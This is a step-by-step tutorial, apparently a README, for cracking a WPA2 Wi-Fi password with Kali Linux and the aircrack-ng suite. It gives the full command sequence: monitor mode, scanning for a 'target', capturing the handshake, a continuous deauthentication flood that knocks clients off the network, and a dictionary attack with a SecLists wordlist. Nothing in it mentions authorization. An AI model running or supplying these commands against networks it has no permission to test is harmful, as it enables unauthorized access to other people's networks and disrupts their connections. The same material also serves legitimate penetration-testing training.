# Tools
To realise the next step you might need some useful tools:
* airmon-ng
* airodump-ng
* aireplay-ng
* aircrack

# Hardware
We are going to use a [Kali Linux](https://www.kali.org/downloads/) VM with a Wireless [Archer T3U Plus](https://www.tp-link.com/us/home-networking/usb-adapter/archer-t3u-plus/) USB Adapatator from Tp-Link.

> **Note 1**: Any other VM which runs the tools needed would be great.

> **Note 2**: Don't forget to add your Wireless USB Adaptateur as a USB device on your VM and to have the drivers needed. There is the one compatible with most of them: [RTL8812xx](https://github.com/nlkguy/archer-t2u-plus-linux).

# Step 1 - Configure the Wireless USB Adapter
We would recommend you to start by updating the packets:

`sudo apt update`

`sudo apt upgrade`

Then we will configure the Wireless USB Adapter into monitor mode. We will begin by listing the wireless interfaces that support monitor mode with:

`sudo airmon-ng`

> **Note 3**: If you don't see anything then verify that your Wireless USB Adaptateur is compatible and reinstall the drivers.

Next, we will activate the monitor mode on your interface:

`sudo airmon-ng start <interface_name>`

We will receive a response that our interface is set as monitor mode. Let's call it wlan0.

> **Note 4**: If you have an error, you might need to run the following command `sudo airmon-ng check kill` and retry `sudo airmon-ng start <interface_name>`.

# Step 2 - List the network around you

We will launch the command:

`sudo airodump-ng wlan0`

Then, you should see an output like the one below.

`CH 13 ][ Elapsed: 52 s ][ 2017–07–23 15:49`

`BSSID PWR Beacons #Data, #/s CH MB ENC CIPHER AUTH ESSID` 

`AB:CD:EF:01:23:F9 -81 19 0 0 3 54e WPA2 CCMP PSK My_WiFi` 

`...`

Now you will be able to find your target, so keep its information for the next step.

# Step3 - Collect the data
Our goals would be to collect enough information and capture a 4-way Handshake.

We will start by running the command `airodump-ng` with four arguments:

* `-w <file_name>` is to create a new file wich will contain the data collected ;
* `-c <channel_number>` is to select the channel we are going to listen ;
* `-bssid <mac_address>` is to select the network ;
* `wlan0` is to specify the interface we are going to use.

The complete command is:

`airodump-ng -w output -c 3 --bssid AB:CD:EF:01:23:F9 wlan0`

If you are impatient to wait for a host to connect or reconnect, you can use this command in a new window to make the process faster:

`aireplay-ng -0 0 -a AB:CD:EF:01:23:F9 wlan0`

After two minutes, you should have collected enough data to stop both commands.

# Step 4 - Crack the password

We will now crack the password with a dictionary list. 

> **Note 5**: If you don't have it on your VM, here is a link that can help you: [SecLists](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

We are going to use the following command:

`aircrack-ng outfile-01.cap -w /usr/share/seclists/Passwords/darkc0de.txt`

Let's wait the `KEY FOUND! [<password>]` and we are done.
